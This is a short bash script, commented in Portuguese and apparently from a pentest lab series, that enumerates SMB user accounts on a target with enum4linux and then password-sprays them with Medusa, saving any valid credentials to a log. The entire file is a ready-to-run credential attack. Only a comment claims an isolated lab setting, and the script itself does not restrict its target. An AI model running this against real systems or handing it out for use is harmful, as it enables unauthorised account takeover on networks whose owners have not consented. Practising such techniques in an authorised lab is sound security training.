#!/bin/bash
# =============================================================================
# 03_smb_password_spraying.sh
# Enumeração de usuários via SMB (RID cycling) e password spraying com Medusa.
# Uso: ./03_smb_password_spraying.sh <IP_DO_ALVO>
# Ambiente: laboratório isolado (rede host-only)
# =============================================================================

set -euo pipefail

ALVO="${1:-192.168.56.102}"
USUARIOS_ENUMERADOS="usuarios_smb_enumerados.txt"
SENHAS="../wordlists/senhas.txt"

echo "[*] 1. Enumerando usuários via SMB (enum4linux)"
enum4linux -U "$ALVO" | tee enum4linux_output.txt

echo "[*] 2. Extraindo nomes de usuário encontrados para uma wordlist própria"
grep -oP '(?<=user:\[).*?(?=\])' enum4linux_output.txt | sort -u > "$USUARIOS_ENUMERADOS" || true
echo "    Usuários extraídos salvos em $USUARIOS_ENUMERADOS"

echo "[*] 3. Password spraying em SMB com Medusa (uma senha comum por vez,"
echo "    reduzindo o risco de lockout de contas)"
medusa -h "$ALVO" \
       -U "$USUARIOS_ENUMERADOS" \
       -P "$SENHAS" \
       -M smbnt \
       -t 2 \
       -f \
       -O resultado_smb.log

echo "[*] Resultado salvo em resultado_smb.log"
